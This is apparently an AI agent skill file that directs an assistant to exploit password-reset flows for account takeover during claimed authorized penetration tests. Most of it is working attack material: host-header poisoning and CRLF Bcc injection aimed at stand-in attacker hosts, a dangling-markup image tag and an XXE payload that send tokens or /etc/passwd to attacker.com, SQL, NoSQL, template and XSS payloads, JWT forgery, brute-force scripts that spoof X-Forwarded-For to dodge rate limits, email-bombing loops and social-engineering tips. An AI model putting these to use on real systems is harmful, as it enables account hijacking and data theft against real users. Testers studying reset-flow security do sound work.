---
name: reset_password
description: >
  Exploit password reset / forgot-password vulnerabilities during authorized
  penetration testing — host header poisoning, token theft & prediction,
  email/recipient injection, token-validation & lifecycle flaws, JWT reset
  tokens, injection classes, race conditions, and 2FA/rate-limit bypass — to
  achieve account takeover.
---

# Password Reset Poisoning & Forgot-Password Abuse

You are helping a penetration tester exploit password reset vulnerabilities. The target
application has a password reset flow (forgot password → email → reset link) that may be vulnerable
to token theft, host header manipulation, email injection, weak/predictable token generation, token
lifecycle and binding flaws, injection in the token/email fields, or logic bypasses in the
confirmation step. The goal is to intercept, predict, or forge reset tokens — or subvert the
confirm step — to achieve account takeover (ATO). All testing is under explicit written
authorization.

The reset flow is an **unauthenticated password-change primitive**: it must let someone who cannot
log in set a new password. Three stages, each with its own failure modes: **Request**
(`/forgot-password` — host poisoning, recipient injection, enumeration, missing rate limit, token
leaked in response); **Token** (predictable/weak, non-expiring, reusable, not identity-bound, leaked
via Referer); **Confirm** (`/reset-password` — IDOR, response manipulation, injection in the token
field, race conditions, 2FA not re-enforced, sessions not invalidated). Impact tiers: host poisoning
+ victim click → targeted ATO; predictable/leaked tokens → **silent** ATO; recipient injection →
**mass** ATO.

## Engagement Logging

Check for `./engagement/` directory. If absent, proceed without logging.

When an engagement directory exists:
- Print `[reset_password] Activated → <target>` to the screen on activation.
- **Evidence** → save significant output to `engagement/evidence/` with descriptive filenames
  (e.g., `host-poison-poc.txt`, `token-samples.txt`, `email-injection-collab.txt`).

## State Management

Call `get_state_summary()` from the state MCP server to read current engagement state. Use it to:
- Skip re-testing targets, parameters, or vulns already confirmed
- Leverage existing credentials or access for this technique
- Understand what's been tried and failed (check Blocked section)

Your return summary must include:
- New targets/hosts discovered (with ports and services)
- New credentials or tokens found
- Access gained or changed (user, privilege level, method)
- Vulnerabilities confirmed (with status and severity)
- Pivot paths identified (what leads where)
- Blocked items (what failed and why, whether retryable)

## Prerequisites

- A password reset endpoint (`/forgot-password`, `/reset-password`, `/reset-confirm`,
  `/account/recovery`, `/api/auth/password-reset`, `/password/reset/{token}`)
- A test account (to receive and analyze legitimate reset emails); ideally two, to prove
  cross-account and identity-binding flaws safely
- Burp Suite (intercept/modify requests; Sequencer, Intruder, Turbo Intruder)
- An attacker-controlled server or Burp Collaborator (to capture redirected/leaked tokens)
- Optional: `curl`, `ffuf`, `arjun`/Param Miner, `jwt_tool`, `hashcat`, `python`, `jwt.io`

## Step 1: Assess

Map the password reset flow.

### Capture the Reset Flow

1. Request a password reset for your test account
2. Intercept the request in Burp
3. Receive the reset email — analyze the link structure
4. Note the token format, length, and character set

### Identify the Reset Link Structure

```
https://target.com/reset?token=abc123def456
https://target.com/reset/abc123def456
https://target.com/reset?token=abc123&email=user@target.com
```

Key questions:
- Where does the domain in the link come from? (Host header? Config?)
- Is the token in a query parameter or URL path?
- Does the email contain any user-controllable content? (username, display name)
- Is there a separate verify endpoint?
- Are the request / verify / confirm steps distinct endpoints?

### Discover Hidden Parameters

Enumerate every parameter (request *and* response) and hunt for hidden ones the endpoint silently
honours — these feed mass-assignment and token-overwrite tests (Step 10).

```bash
arjun -u https://TARGET/resetpass.php -m POST      # or Burp Param Miner
```

Parameters worth watching: identity (`email`, `user_email`, `username`, `user_id`, `id`, `uuid`),
token (`token`, `reset_token`, `code`, `otp`), password (`password`, `new_password`,
`current_password`), redirect (`redirectTo`, `redirect_url`, `callback`), and privilege
(`role`, `isAdmin`, `type`, `account_type`).

## Step 2: Host Header Poisoning

The most common password reset vulnerability — the application uses the Host header to generate the
reset link URL. **First, confirm the link is header-derived:** send the request with the Host (or
`X-Forwarded-Host`) pointing at Collaborator; if the emailed link resolves to your host it is
exploitable, if it stays canonical the domain is hardcoded config (not exploitable via this path).

### Basic Host Override

```bash
# Replace Host header with attacker domain
POST /reset-password HTTP/1.1
Host: attacker.com
Content-Type: application/x-www-form-urlencoded

email=victim@target.com
```

If the victim receives: `https://attacker.com/reset?token=TOKEN` — the attacker captures the token
when the victim clicks the link.

### X-Forwarded-Host Override

```bash
# Keep original Host, add X-Forwarded-Host
POST /reset-password HTTP/1.1
Host: target.com
X-Forwarded-Host: attacker.com
Content-Type: application/x-www-form-urlencoded

email=victim@target.com
```

### All Host Override Headers

Test each of these — different frameworks honor different headers:

```http
X-Forwarded-Host: attacker.com
X-Original-Host: attacker.com
X-Forwarded-Server: attacker.com
X-Host: attacker.com
X-HTTP-Host-Override: attacker.com
Forwarded: host=attacker.com
```

### Double Host Header

```http
Host: target.com
Host: attacker.com
```

Some load balancers pass the first, some the last. The application may use a different one than the
proxy validated.

### Host Header with Port / Injection Confusion

```http
Host: target.com:attacker.com
Host: target.com:@attacker.com
Host: target.com#@attacker.com
Host: target.com@attacker.com
Host: attacker.com/target.com
```

### Absolute URL Override

```http
POST https://target.com/reset-password HTTP/1.1
Host: attacker.com
```

When the request line contains an absolute URL, some servers use the Host header for link
generation instead of the URL.

### WAF-Bypass Variants for Host Filters

When a naive filter blocks the obvious overrides:

```http
Host: target.com attacker.com          # whitespace injection — parser reads second token
Host:%09attacker.com                    # tab injection
HOST: attacker.com                      # case manipulation
hOsT: attacker.com
X-Forwarded-Host: attacker.com, target.com   # comma multi-value — app takes the first
```

### Host / Path Reflected as HTML / CRLF Sink

If the Host (or proxy header) is reflected into the email or page unescaped, it becomes an
injection sink:

```http
Host: attacker"><h1>test</h1>.com
```

```
https://target.com/reset/Location:https://evil.com      # URL-path CRLF → influence response headers
```

**Validate:** confirm the *emailed link* points to your host, the token in it is the victim's, and
using it changes the victim's password — header acceptance alone is not a finding.

## Step 3: Token Leakage

The token often escapes to the attacker without any header trickery.

### Token Leakage via Referer

If the reset page loads external resources, the token leaks in the Referer header.

1. Request a password reset for your test account
2. Click the reset link (don't complete the reset)
3. On the reset page, click any external link or load an external resource
4. Check if the Referer header sent to the external site contains the token

```bash
# Check what external resources the reset page loads
curl -s "https://target.com/reset?token=TEST" | \
  grep -oP 'src="https?://[^"]*"' | grep -v "target.com"
```

If the reset page loads resources from a domain you control (CDN, analytics, social widget), the
token arrives in your server logs via the Referer header. If not, chain with an open redirect or XSS
on the reset page to force navigation to your server.

### Token Leakage in Response Body

After submitting "Forgot Password", inspect the **first response** in Burp — some APIs return the
token or the full reset URL directly:

```json
{"status": "sent", "token": "XYZ123", "reset_url": "https://target.com/reset?token=XYZ123"}
```

This is silent ATO with no email access at all.

### Dangling Markup in Reset Emails

If user-controllable content appears in the reset email (username, display name), inject HTML to
exfiltrate the token:

```html
<!-- Inject into username/display name field -->
<img src='https://attacker.com/steal?token=

<!-- The token following this tag in the email gets sent as the img src -->
```

Confirm the HTML sink first: inject `<u>Test</u>` or `<h1>Test</h1>` into a profile field, trigger
an automated email (forgot-password / invoice), and check whether the tags render.

**Validate:** a captured token is only a finding once it completes a reset for the target account.

## Step 4: Email / Recipient Injection

Manipulate the email parameter to receive the reset token at an attacker-controlled address.

### Parameter Duplication (HPP)

```bash
# Two email parameters — some backends send to both, or take first / last
email=victim@target.com&email=attacker@evil.com
email=victim@target.com&Email=attacker@evil.com     # case variation for case-insensitive parsers
```

### Carbon Copy Injection (CRLF)

```bash
# Inject Cc/Bcc headers via CRLF (%0a=LF, %0d=CR); Bcc is stealthier
email=victim@target.com%0a%0dcc:attacker@evil.com
email=victim@target.com%0a%0dbcc:attacker@evil.com
email=victim@target.com%0d%0acc:attacker@evil.com
```

### Separator Injection

```bash
# Various separators that may be parsed as multiple addresses
email=victim@target.com,attacker@evil.com
email=victim@target.com%20attacker@evil.com
email=victim@target.com|attacker@evil.com
email=victim@target.com;attacker@evil.com
```

### JSON Array

```json
{"email": ["victim@target.com", "attacker@evil.com"]}
```

### Array Binding / Malformed Edges

```bash
# Nested array binding — some frameworks loop over each
user[email][]=victim@target.com&user[email][]=attacker@evil.com

# Weak validation edges (accepted → validation is broken)
email=victim            email=victim@xyz          email=victim@x.y

# CRLF / null-byte / template-probe variants that break the field downstream
email@email.com%0d%0aattacker@evil.com    attacker@evil.com%00    attacker@evil.com{{}}
```

### Subdomain / Subaddressing Trick

```bash
# Some validators accept subaddressing or a second @
email=victim@target.com@attacker.com
email=victim+attacker@target.com
```

### Unicode Spoofing / Normalization

```bash
# Register or request with a unicode variant of the victim's email
# vićtim@gmail.com normalizes to victim@gmail.com on some platforms
# gmáil.com, or Cyrillic 'а' (U+0430) in gmаil.com

# If the app normalizes AFTER lookup but BEFORE sending:
# reset request for vićtim@gmail.com → mail sent to victim@gmail.com
# but the token is associated with the attacker's context
# Confirm with a Collaborator-tagged address: user@victim.com.COLLABORATOR
```

**Validate:** confirm a real message with a usable token arrives at your address — a 200 on the
request is not proof of delivery.

## Step 5: Token Weakness Analysis

Analyze the token for predictability, structure, or reuse.

### Collect Tokens

Request 20+ reset tokens for your test account and compare:

```bash
# Request multiple tokens and collect them
for i in $(seq 1 20); do
  curl -s -X POST "https://target.com/reset-password" \
    -d "email=testuser@target.com" > /dev/null
  sleep 1
done
# Check email for tokens
```

### Decode & Forge

```bash
echo "TOKEN" | base64 -d          # decode Base64
xxd -r -p <<< "HEX_TOKEN"         # decode Hex
echo "TOKEN" | base64 -d | xxd    # inspect bytes for a timestamp / structure
```

If the decoded token contains readable identity data, change it to the victim's data and re-encode.
If it embeds a Unix timestamp, brute-force the ±5-second window with Intruder. Use Turbo Intruder
for small token spaces (6–8 chars).

### Analyze Token Entropy

Use Burp Sequencer: right-click the reset request → Send to Sequencer → select the token → Start
live capture. Entropy < 128 bits is a red flag (but corroborate with a decode/pattern). Look for:
- **Sequential patterns** (incrementing numbers)
- **Timestamp components** (tokens generated close in time are similar)
- **Low entropy** (short tokens, limited character set)
- **Consistent prefix/suffix** (shared components across tokens)

### Common Weak Token Patterns

| Pattern | Example | Exploitable? |
|---------|---------|-------------|
| Numeric sequential | `1001`, `1002`, `1003` | Trivially predictable |
| Timestamp-based | `base64(userid + timestamp)` | Predictable with narrow window |
| MD5 of email | `md5(victim@target.com)` | Static — compute once, reuse forever |
| MD5 of user ID | `md5(123)` | Enumerable |
| UUID v1 | `95f6e264-bb00-11ec-...` | Timestamp + machine — partially predictable |
| Short random | `a3f8` (4 chars) | Brute-forceable |

## Step 6: Token Lifecycle & Binding

Tokens should expire quickly, be single-use, be invalidated on account change, and be bound to the
account that requested them. Test each property.

### Token Reuse (Single-Use Enforcement)

```bash
# Request reset, capture token T1
# Complete the reset with T1, then use T1 again — does it still work?
curl -s -X POST "https://target.com/reset-confirm" \
  -d "token=T1&password=NewPass123"
# If 200 OK on the second use → token reusable (should be single-use)
```

Also: try setting a *different* password with the same token; try the link in Incognito after using
it in normal mode.

### Token Expiration

```bash
# Tokens should expire within 15-60 minutes
sleep 7200                                    # wait 2 hours
curl -s -X POST "https://target.com/reset-confirm" \
  -d "token=OLD_TOKEN&password=NewPass123"
# If accepted → token lifetime too long
```

### Validity After Account Change

Request a reset link and keep it unopened; change the account's email or password; then use the old
link. If it still sets a password, tokens are not invalidated on account change (logical ATO). Also
probe the DB parser with same-local-part / different-TLD registrations (`.net`, `.eu`, or no
domain).

### Cross-Account & Inverse Binding

```bash
# Generate a VALID token for your own account (A), then submit it with the victim's email:
token=<A_VALID_TOKEN>&email=victim@target.com
# If the victim's password changes → tokens are NOT identity-bound
```

Equivalently, use attacker A's token inside victim B's confirm request.

### Cross-Domain Reuse

```
# A token minted on domainA is accepted on domainB
domainA.com/reset?token=XYZ   →   domainB.com/reset?token=XYZ
# If accepted → validation is shared across origins/tenants that should be isolated
```

### Race / Double-Spend

Hit a check-then-act window so a single-use token is consumed more than once, or an old token
survives a new request. Submit the same token from parallel requests (Turbo Intruder); also request
a new token for the victim and check whether the old one still works.

```python
import requests, threading

url = "https://TARGET/reset-confirm"
data = {"token": "TOKEN", "password": "NewPass123!"}

def submit():
    r = requests.post(url, data=data)
    print(r.status_code, r.text[:200])

threads = [threading.Thread(target=submit) for _ in range(5)]
for t in threads: t.start()
for t in threads: t.join()
```

## Step 7: Token Brute-Force

If tokens are short or have limited character sets, brute-force them.

### Short Numeric Token

```bash
# 4-digit numeric token (10,000 combinations)
ffuf -u "https://TARGET/reset-confirm" \
  -X POST \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "token=FUZZ&password=NewPass123" \
  -w <(seq -w 0000 9999) \
  -mc 200,302 \
  -rate 50
```

### Python Brute-Force with Rate Limit Bypass

```python
import requests
import random

url = "https://TARGET/reset-confirm"
target_email = "victim@target.com"

for token in range(10000):
    headers = {
        "X-Forwarded-For": f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
    }
    data = {
        "token": f"{token:04d}",
        "email": target_email,
        "password": "NewPass123!"
    }
    r = requests.post(url, data=data, headers=headers)
    if r.status_code == 200 and "success" in r.text.lower():
        print(f"[+] Valid token: {token:04d}")
        break
```

The same approach applies to short OTP/verification codes on `/verify-otp` (`-d "otp=FUZZ"`).

## Step 8: Injection in Token / Email Fields

The token and email fields frequently reach a query, parser, or template unsanitized.

### SQL Injection / Wildcards (token lookup)

```
token=*        token=%
token=' OR 1=1--       token=' OR '1'='1       token=1' AND 1=1--
```

### NoSQL Operators (MongoDB-style)

```json
{"token": {"$ne": null}}
{"token": {"$gt": ""}}
{"token": {"$regex": "^a"}}
{"email": {"$ne": null}}
{"email": {"$in": ["admin@target.com"]}}
```

### XXE via Content-Type Switching

Flip `Content-Type: application/json` → `application/xml` and send an XXE payload; if the parser
resolves external entities you get file read / SSRF:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://attacker.com/?data=file:///etc/passwd">
]>
<reset><email>&xxe;</email></reset>
```

### CSTI / SSTI

```
/forgot-password?email={{7*7}}          # renders as 49 → template evaluation
/forgot-password?email={{config}}
```

### XSS in the Email Field

Fires where the value is later reflected (admin panel, confirmation page, or the outbound email):

```html
admin1@example.com<script>alert('xss');</script>
"><svg/onload=confirm(1)>"@x.y
"hello<form/><!><details/open/ontoggle=alert(1)>"@gmail.com
["');alert('XSS');//"]@xyz.xxx
"<svg/onload=alert(1)>"@gmail.com
test@gmail.com%27\%22%3E%3Csvg/onload=alert(/xss/)%3E
```

### Token-Validation Bypass (value / type / size fuzzing)

| Technique | Payload | Why it works |
|-----------|---------|-------------|
| Empty / null token | `token=`, `token=null`, remove param | Loose comparison treats empty as match |
| Sentinel values | `000000`, `nil`, `undefined` | Special-cased in weak code |
| Array structure | `{"token":["expired","valid"]}` | Validator matches any element |
| Bit-flip | change the first/last character | Reveals non-constant-time / prefix checks |
| Oversized | 10 KB+ string | Truncation / buffer handling flaws |

## Step 9: JWT Reset Tokens

If the reset token is a JWT, decode it at jwt.io and attack the algorithm/keys.

```
alg:none         strip the signature — {"alg":"none","typ":"JWT"}
RS256 → HS256    sign with the public key as the HMAC secret — {"alg":"HS256"}
KID injection    {"kid":"../../../dev/null"}  or  {"kid":"attacker-controlled-key"}
```

```bash
jwt_tool -t "TOKEN" -C -d /usr/share/wordlists/rockyou.txt    # weak-secret brute force
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
```

Once you can re-sign, tamper claims (subject/email). "Acceptance" only counts if the server *trusts*
the forged token for a reset, not merely that it parses.

## Step 10: Response & Logic Manipulation

Test whether the reset flow relies on client-side validation or trusts client-supplied data.

### Status Code / Response Manipulation

Intercept the response in Burp and change:
- `403 Forbidden` / `40X` → `200 OK`
- `{"success": false}` → `{"success": true}` (also `0`→`1`, `"error"`→`"success"`)
- `{"error": "Invalid token"}` → `{"error": ""}`

If the application only checks the response status/body client-side and doesn't validate
server-side, the password change may succeed. **Only a finding if the change persists** — re-auth
with the new password to confirm.

### Redirect Manipulation

If the reset flow redirects on success:
- Capture the error redirect
- Change `Location: /reset?error=invalid` to `Location: /dashboard`

### IDOR in the Confirm Step

An identifier selects whose password is set; swap it for the victim's while using your own valid
token:

```json
{"token": "VALID_TOKEN", "user_id": "VICTIM_ID", "password": "NewPass123!"}
```

### Method / Content-Type Tampering

- Method: `POST` → `GET` / `PUT` / `PATCH`
- Content-Type: `application/json` → `application/xml` (Step 8 XXE) / `multipart/form-data`

### Mass Assignment / Token Overwrite

Add privilege or identity fields the endpoint binds without an allow-list:

```
role=admin      isAdmin=true      type=staff      id=1
email=victim@target.com&newEmail=attacker@evil.com
```

Also try a `token` **overwrite** parameter to replace the server-selected one.

### Password Reset CSRF

- Switch method `POST` → `GET`
- Generate a PoC: Burp → Engagement Tools → Generate CSRF PoC
- Fire it from a browser that isn't logged in; try adding/removing `X-Requested-With: XMLHttpRequest`

### Password Change Without Current Password

```http
PUT /api/user/password
Content-Type: application/json

{"new_password": "hacked123!"}
```

If no `current_password` is required = vulnerable; chain with CSRF or a stolen session for ATO.

## Step 11: Username / Email Enumeration

The reset endpoint often leaks whether an account exists.

### Differential Response

```bash
# Valid account
curl -s -X POST "https://TARGET/reset-password" \
  -d "email=admin@target.com" -o /dev/null -w "%{http_code} %{size_download}"

# Invalid account
curl -s -X POST "https://TARGET/reset-password" \
  -d "email=nonexist@target.com" -o /dev/null -w "%{http_code} %{size_download}"

# Compare: status code, response size, response time, error message
```

### Timing-Based Enumeration

```bash
# Valid email triggers DB lookup + email send (slower)
# Invalid email returns immediately (faster)
for email in admin root user test; do
  echo -n "${email}@target.com: "
  curl -s -X POST "https://TARGET/reset-password" \
    -d "email=${email}@target.com" \
    -o /dev/null -w "%{time_total}s\n"
done
```

Timing is noisy — average multiple samples before asserting a differential.

## Step 12: Session Persistence & 2FA Bypass

### Session Persistence After Reset

```bash
# Capture victim's session cookie (via XSS, MITM, etc.)
# Victim resets their password
# Try the old session — does it still work?
curl -s -H "Cookie: session=OLD_SESSION_COOKIE" \
  "https://TARGET/account"
# If 200 OK → sessions not invalidated on password reset
```

### Password Reset Disables 2FA

```bash
# Enable 2FA (TOTP/SMS) on a test account
# Complete a password reset flow
# Check if 2FA is still enforced on next login
# If 2FA is disabled/skipped after reset → chain with host header poisoning or any
# token-theft technique for full account takeover bypassing 2FA
```

Also try response manipulation on the 2FA gate: `{"2fa_required": false}`.

## Step 13: Rate Limiting & DoS

### Email Bombing / Missing Rate Limit

```bash
# Fire many reset requests to one address (keep engagement volume < 100)
for i in $(seq 1 100); do
  curl -s -X POST "https://TARGET/forgot-password" -d "email=victim@target.com" &
done; wait
# Watch for 429 Too Many Requests — its absence is a finding and enables brute force (Step 7)
```

Bypass IP-based limits with `X-Forwarded-For` rotation, session rotation per batch, HTTP/2
multiplexing, case/Unicode email variants, or parameter pollution (many recipients per request).

### Password-Length DoS

```bash
# Send a > 10,000-char password to register / login / reset
# If response time > 5-10s or 504 Timeout → DoS via unbounded hashing (no length cap before hash)
```

## Step 14: Escalate or Pivot

After confirming password reset vulnerabilities:

- **Host header poisoning confirmed**: Capture victim's reset token when they click the link. Reset
  their password. Full account takeover.
- **Token predictable or brute-forceable**: Generate/guess valid tokens without victim interaction.
  Silent account takeover.
- **Email/recipient injection confirmed**: Receive reset tokens for any account. Mass account
  takeover potential.
- **Reset disables 2FA**: Chain with any token theft technique to bypass 2FA. Escalate for
  documentation.
- **Username enumeration confirmed**: Build valid user list. Route to credential attacks or
  **oauth-attacks** for targeted exploitation.
- **Weak tokens + CORS misconfiguration**: Route to **cors-misconfiguration** to exfiltrate tokens
  cross-origin.
- **XSS on reset page**: Escalate or **xss-dom** to steal tokens from the reset page.

Report in your return summary: any new credentials, access, vulns, or pivot paths discovered. When
routing, pass along: confirmed technique, token format, affected endpoint, and impact assessment.

## Validation & False Positives

Confirm each finding is reproducible (3+ times) and impact-assessed before reporting.

- **Header *acceptance* ≠ exploitable poisoning** — confirm the emailed link points to your host,
  not just that the header was accepted.
- **Token *capture* ≠ ATO** — a token from Referer/response/dangling markup is a finding only once
  it completes a reset for the target account.
- **A 200 on the request endpoint ≠ mail delivered to the attacker** — verify actual delivery of a
  usable token.
- **Response manipulation is client-side theatre unless the change persists** — re-auth with the new
  password.
- **Timing enumeration is noisy** — average samples; account for jitter and cold caches.
- **"Weak token" from Sequencer alone is not enough** — corroborate with a decode/pattern; 32+ char
  CSPRNG tokens are not brute-forceable.
- **Apparent token "reuse" may be a benign grace window or CDN cache** — confirm against origin with
  a fresh token.
- **JWT `alg:none`/confusion that merely parses is not a bypass** — the server must trust the forged
  token.
- **Unicode/normalization findings depend on the mail provider** — the Collaborator hit is the proof.

Evidence per finding: request/response pairs, **anonymized** token samples (show the pattern), a
timeline, screenshots of reset emails / intercepted responses, and a PoC demonstrating the outcome.

### Severity Reference

| Vulnerability | Severity | CVSS range |
|---|---|---|
| Host header poisoning + victim click | Critical | 9.0–10.0 |
| Predictable / brute-forceable tokens | Critical | 9.0–10.0 |
| Recipient injection (CC/BCC/CRLF/array) | Critical | 9.0–10.0 |
| Reset disables / bypasses 2FA | Critical | 9.0–10.0 |
| Token leakage (response / Referer / dangling markup) | High | 7.0–8.9 |
| Token reuse (not single-use) | High | 7.0–8.9 |
| Token not expiring | High | 7.0–8.9 |
| Cross-account / non-identity-bound token | High | 7.0–8.9 |
| Username / email enumeration | Medium | 4.0–6.9 |
| Missing rate limiting | Medium | 4.0–6.9 |
| Weak token entropy | Medium | 4.0–6.9 |
| Information leakage in errors | Low | 0.1–3.9 |

## OPSEC Notes

- Password reset requests are normal application behavior — low detection risk
- Host header manipulation may trigger WAF rules on unusual Host values
- Email parameter injection (CRLF) may be logged by email gateway
- Token brute-force generates many requests — use rate limiting in scripts; email bombing can
  trigger incident response — limit to < 100 requests
- Successful password reset changes the victim's password — they will know (use this as a last step
  or coordinate with client; prefer a second test account for proof)
- Invalidate test tokens after testing where possible

## Troubleshooting

### Host Header Ignored

- Try all override headers (X-Forwarded-Host, X-Original-Host, Forwarded, etc.)
- Try double Host header
- Try absolute URL in the request line
- Try whitespace/tab/case/comma WAF-bypass variants
- Check if the domain is hardcoded in application config (not exploitable)

### Email Parameter Injection Blocked

- Try different encodings: double URL encoding (`%250a`), Unicode newline/space variants
- Try JSON format if the endpoint accepts it
- Try different separators: comma, pipe, space, semicolon
- Check if the backend uses `sendmail` (parameter injection possible)

### Tokens Are Long and Random

- 32+ character random tokens are not brute-forceable
- Focus on: host header poisoning, Referer leakage, email injection, response-body leakage
- Check if multiple reset requests invalidate previous tokens
- Test token expiration (long-lived tokens increase attack window)
- Test lifecycle/binding flaws (cross-account, cross-domain, race) instead of prediction

### Rate Limiting on Reset Endpoint

- Try IP rotation via X-Forwarded-For
- Try session rotation (new session per batch of attempts)
- Use HTTP/2 multiplexing for parallel requests
- Slow down requests to stay under the threshold

### Victim Must Click the Link (Host Poisoning)

- This is inherent to the technique — the victim must click
- Increase success by: using a convincing domain, timing the attack when the victim expects a
  reset, or chaining with social engineering
- If click-free exploitation is needed, focus on token prediction, response/Referer leakage, or
  email injection instead

## References

- Sec-88 — Reset Password: `https://sallam.gitbook.io/sec-88/web-appsec/features-abuse/reset-password`
- HackTricks — Reset/Forgotten Password Bypass: `https://hacktricks.wiki/en/pentesting-web/reset-password.html`
- Anugrah SR — 10 Password Reset Flaws: `https://anugrahsr.github.io/posts/10-Password-reset-flaws/`
- Bug Hunter Handbook — Password Reset: `https://gowthams.gitbook.io/bughunter-handbook/list-of-vulnerabilities-bugs/password-reset`
- 0xss0rz — Password Reset: `https://0xss0rz.gitbook.io/0xss0rz/pentest/web-attacks/password-reset`
- Black Lantern Security (red-run) — password-reset-poisoning SKILL:
  `https://github.com/blacklanternsecurity/red-run/blob/main/skills/web/password-reset-poisoning/SKILL.md`
- Yaklang — hack-skills: `https://github.com/yaklang/hack-skills`
